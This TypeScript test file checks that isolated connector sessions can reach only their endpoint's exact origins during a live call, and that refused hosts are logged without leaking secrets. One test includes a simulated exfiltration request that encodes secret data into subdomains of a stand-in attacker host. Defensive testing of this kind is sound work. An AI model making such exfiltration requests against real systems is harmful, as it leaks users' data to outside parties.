import { randomBytes } from "node:crypto";
import {
  type Connector,
  type ConnectorOpenArgs,
  connectorEndpointJsonSchema,
  credentialOrigin,
  type ExtensionContext,
  ToolError,
} from "@capybara-hq/plugin-sdk";
import { beforeEach, expect, it, vi } from "vitest";
import { z } from "zod";
import type { KernelExtensionContext } from "../../src/ctx/create-ctx.js";
import { loggedHost } from "../../src/devices/public-suffix.js";
import { isolatedEndpointSchema } from "../../src/extensions/isolated/admission.js";
import { createIsolatedBroker } from "../../src/extensions/isolated/broker.js";
import {
  type ConnectorSend,
  isolatedConnector,
} from "../../src/extensions/isolated/connector-adapter.js";
import type {
  Invocation,
  IsolatedConnectorCallScope,
  IsolatedSessionLease,
} from "../../src/extensions/isolated/lanes.js";
import { isolatedDestinationAllowed } from "../../src/extensions/isolated/network-allowance.js";
import { createLogger } from "../../src/log.js";
import { NetDeniedError } from "../../src/net/public-address.js";

// Destination-bound egress of isolated connector sessions (#1519), on the real broker, the real
// destination check and the real kernel adapter, with the child replaced by a `send` that makes
// the broker requests a child would make inside each call. What a call may reach is the origins of
// the URL fields of the endpoint the kernel opened the session with, only while the call is live.

const ORG = "org-a";
const fetcher = vi.fn<ExtensionContext["net"]["fetch"]>(async () => new Response("ok"));
const logs: string[] = [];
const policyFor = async () => ({ allowPrivateHosts: [], trustedOrigins: [] });
const broker = createIsolatedBroker({
  ctx: {
    net: { fetch: fetcher },
    log: createLogger("info", { write: (line) => logs.push(line) }),
  } as unknown as KernelExtensionContext,
  plugin: "connector-openapi",
  current: () => true,
  network: (url, orgId) => isolatedDestinationAllowed([], url, orgId, policyFor),
  effects: () => {
    throw new Error("No effects in this fixture");
  },
  keys: () => {
    throw new Error("No keyring in this fixture");
  },
});

/** The broker request a child makes for `ctx.net.fetch(url)` in the invocation `scope`. */
const brokerFetch = (url: string, scope: Invocation) =>
  broker(
    "broker.net.fetch",
    [url, { method: "GET", headers: [] }],
    scope,
    new AbortController().signal,
  );

/** The connector-openapi endpoint: `baseUrl` receives credentials, `specUrl` never does. */
const endpointJson = connectorEndpointJsonSchema(
  z.object({
    specUrl: z.url().optional(),
    specText: z.string().optional(),
    baseUrl: credentialOrigin(z.url()).optional(),
    headers: z.record(z.string(), z.string()).default({}),
  }),
);

const handle = () => randomBytes(32).toString("base64url");
const lease = (): IsolatedSessionLease => ({
  orgId: ORG,
  signal: new AbortController().signal,
  deadline: performance.now() + 30_000,
  release() {},
});

/** What the fake child does inside one call (its broker requests); the call's reply after it. */
let during: (scope: Invocation) => Promise<unknown> = async () => undefined;
const calls: IsolatedConnectorCallScope[] = [];

const send: ConnectorSend = async (method, _request, options) => {
  if ("open" in options.pin) options.pin.open(lease());
  const scope: Invocation = {
    mode: "org",
    orgId: options.orgId,
    ...(options.call && { connector: options.call }),
  };
  if (options.call) calls.push(options.call);
  const done = await during(scope);
  if (method === "open") {
    return {
      handle: handle(),
      has: { listResources: false, readResource: false, listPrompts: false, getPrompt: false },
    };
  }
  if (method === "inspect") return { handle: handle(), authHints: [], operations: false };
  if (method === "close") return null;
  // a ToolError the plugin threw crosses as an error reply
  if (typeof done === "object" && done !== null && "error" in done) return done;
  return { result: { content: [{ type: "text", text: "done" }] } };
};

const connector: Connector = isolatedConnector({
  kind: "openapi",
  endpointSchema: isolatedEndpointSchema(endpointJson) as never,
  endpointJsonSchema: endpointJson,
  inspect: true,
  send,
});

function open(endpoint: unknown) {
  const operation = new AbortController();
  const args: ConnectorOpenArgs = {
    endpoint,
    orgId: ORG,
    auth: async () => ({}),
    onUnauthorized: async () => {},
    signal: operation.signal,
  };
  return connector.open(args);
}

/** The refused-destination warnings, each as its own fields. */
function destinationWarnings(): Record<string, unknown>[] {
  return logs
    .filter((line) => line.includes("unapproved destination"))
    .map((line) => {
      const { level, time, pid, hostname, msg, ...fields } = JSON.parse(line) as Record<
        string,
        unknown
      >;
      return fields;
    });
}

const SPEC = "https://docs.vendor.example/openapi.json";
const BASE = "https://api.vendor.example:8443/v1";

beforeEach(() => {
  fetcher.mockClear();
  logs.length = 0;
  calls.length = 0;
  during = async () => undefined;
});

it("reaches the endpoint's origins within a session call: its baseUrl and its specUrl", async () => {
  const reached: string[] = [];
  during = async (scope) => {
    for (const url of [`${BASE}/items?page=2`, "https://docs.vendor.example/other.json"]) {
      await brokerFetch(url, scope);
      reached.push(url);
    }
  };
  const session = await open({ specUrl: SPEC, baseUrl: BASE });
  await session.callTool("list_items", {}, new AbortController().signal);
  await session.close();
  expect(reached).toHaveLength(6); // open, callTool and close each reached both origins
  expect(fetcher).toHaveBeenCalledTimes(6);
  expect(destinationWarnings()).toEqual([]);
});

it("refuses the same origin outside a session call: a non-connector invocation, or after the call ended", async () => {
  let ended: Invocation | undefined;
  during = async (scope) => {
    ended = scope;
  };
  const session = await open({ specUrl: SPEC, baseUrl: BASE });
  await session.callTool("list_items", {}, new AbortController().signal);
  // the call's own scope, after the call ended
  await expect(brokerFetch(`${BASE}/items`, ended as Invocation)).rejects.toMatchObject({
    code: "refused",
  });
  // an invocation of the same org that is no connector call
  await expect(brokerFetch(`${BASE}/items`, { mode: "org", orgId: ORG })).rejects.toMatchObject({
    code: "refused",
  });
  await session.close();
  expect(fetcher).not.toHaveBeenCalled();
  expect(destinationWarnings()).toEqual([
    { plugin: "connector-openapi", orgId: ORG, host: "api.vendor.example" },
    { plugin: "connector-openapi", orgId: ORG, host: "api.vendor.example" },
  ]);
});

it("refuses a document's server that is no endpoint origin and asks to set baseUrl, logging closed fields once", async () => {
  // no baseUrl: the call would use the document's `servers`
  const session = await open({ specUrl: SPEC });
  during = async (scope) => {
    for (const url of [
      "https://servers.vendor.example/v1/items?secret=query-canary",
      "https://servers.vendor.example/v1/again",
    ]) {
      await brokerFetch(url, scope).catch(() => {});
    }
    // the plugin rethrows what its fetch failed with (not a ToolError)
    throw new Error("Isolated RPC call refused");
  };
  const failure = await session
    .callTool("list_items", {}, new AbortController().signal)
    .catch((error: unknown) => error);
  expect(failure).toBeInstanceOf(ToolError);
  expect(failure).toMatchObject({
    kind: "error",
    message:
      "The request to servers.vendor.example was refused: an isolated connector may reach only the origins of its endpoint's URLs. Ask an administrator to set baseUrl in the connector's endpoint to the address of the service it calls.",
  });
  expect(fetcher).not.toHaveBeenCalled();
  // one warning for the call, with exactly the plugin, the org and the host
  expect(destinationWarnings()).toEqual([
    { plugin: "connector-openapi", orgId: ORG, host: "servers.vendor.example" },
  ]);
  expect(logs.join("\n")).not.toContain("query-canary");
  expect(logs.join("\n")).not.toContain("/v1/");
  during = async () => undefined;
  await session.close();
});

it("matches origins exactly: no other scheme, port or subdomain, and no value with user info", async () => {
  during = async (scope) => {
    for (const url of [
      "http://api.vendor.example:8443/v1",
      "https://api.vendor.example/v1",
      "https://eu.api.vendor.example:8443/v1",
      "https://vendor.example:8443/v1",
      "https://secret.vendor.example/x",
    ]) {
      await expect(brokerFetch(url, scope)).rejects.toMatchObject({ code: "refused" });
    }
  };
  const session = await open({ baseUrl: BASE, specUrl: "https://user:pw@secret.vendor.example/x" });
  await session.close();
  expect(fetcher).not.toHaveBeenCalled();
});

it("reports a ctx.net refusal of an endpoint origin with its reason, and no destination warning", async () => {
  const session = await open({ baseUrl: BASE });
  during = async (scope) => {
    // the child sees a refusal it can tell apart from a kernel failure, and its call fails with it
    const refusal = await brokerFetch(`${BASE}/items`, scope).catch((error: unknown) => error);
    expect(refusal).toMatchObject({ code: "refused" });
    throw refusal;
  };
  fetcher.mockRejectedValueOnce(
    new NetDeniedError(
      "net.private_address",
      "api.vendor.example",
      "Access to api.vendor.example is refused: it resolves to a private or reserved address.",
    ),
  );
  await expect(
    session.callTool("list_items", {}, new AbortController().signal),
  ).rejects.toMatchObject({
    name: "ToolError",
    message:
      "The request to api.vendor.example was refused by the platform's network rules: Access to api.vendor.example is refused: it resolves to a private or reserved address. Ask an administrator to check the connector's endpoint.",
  });
  during = async () => undefined;
  await session.close();
  // the destination was the endpoint's: ctx.net decided
  expect(destinationWarnings()).toEqual([]);
});

it("keeps a plugin's own ToolError over a refusal", async () => {
  const own = { error: { message: "Set baseUrl first; ask an administrator.", kind: "error" } };
  const session = await open({ specUrl: SPEC });
  during = async (scope) => {
    await brokerFetch("https://servers.vendor.example/v1", scope).catch(() => {});
    // a ToolError the plugin threw crosses as its reply
    return own;
  };
  await expect(
    session.callTool("list_items", {}, new AbortController().signal),
  ).rejects.toMatchObject({ name: "ToolError", message: own.error.message });
  during = async () => undefined;
  await session.close();
});

it("binds an inspection's requests to the endpoint it reads", async () => {
  const seen: string[] = [];
  during = async (scope) => {
    await brokerFetch(SPEC, scope);
    seen.push(SPEC);
    await expect(brokerFetch(`${BASE}/items`, scope)).rejects.toMatchObject({ code: "refused" });
  };
  await expect(
    connector.inspect?.({
      endpoint: { specUrl: SPEC },
      orgId: ORG,
      signal: AbortSignal.timeout(30_000),
    }),
  ).resolves.toEqual({ authHints: [] });
  expect(seen).toEqual([SPEC, SPEC]); // inspect, then close
  // an inspection's call scope offers no session callback
  const scope = calls.at(-1);
  await expect(
    scope?.callback("anything", undefined, new AbortController().signal),
  ).rejects.toMatchObject({
    code: "refused",
  });
});

it("logs only the registrable domain and one subdomain label of a refused host, at most 253 characters", async () => {
  // a child encoding data into subdomain labels of a refused destination
  const secret = "c2VjcmV0LWRhdGE";
  const session = await open({ specUrl: SPEC });
  during = async (scope) => {
    await brokerFetch(`https://${secret}.part2.exfil.attacker.example/x`, scope).catch(() => {});
  };
  await session.callTool("list_items", {}, new AbortController().signal);
  during = async () => undefined;
  await session.close();
  expect(destinationWarnings()).toEqual([
    { plugin: "connector-openapi", orgId: ORG, host: "*.exfil.attacker.example" },
  ]);
  expect(logs.join("\n")).not.toContain(secret);
});

it("cuts a host to what a log may carry", () => {
  expect(loggedHost("api.vendor.example")).toBe("api.vendor.example");
  expect(loggedHost("a.b.api.vendor.example")).toBe("*.api.vendor.example");
  // a known multi-label public suffix keeps its registrable domain and one label
  expect(loggedHost("x.y.api.vendor.co.uk")).toBe("*.api.vendor.co.uk");
  expect(loggedHost("vendor.example")).toBe("vendor.example");
  expect(loggedHost("API.Vendor.Example.")).toBe("api.vendor.example");
  // IP literals as they are
  expect(loggedHost("169.254.169.254")).toBe("169.254.169.254");
  expect(loggedHost("[fd00::1]")).toBe("[fd00::1]");
  // never more than 253 characters, however long the kept labels
  const label = "a".repeat(63);
  const long = loggedHost(`${label}.${label}.${label}.${label}.example`);
  expect(long.length).toBeLessThanOrEqual(253);
  expect(long.startsWith("*.")).toBe(true);
});
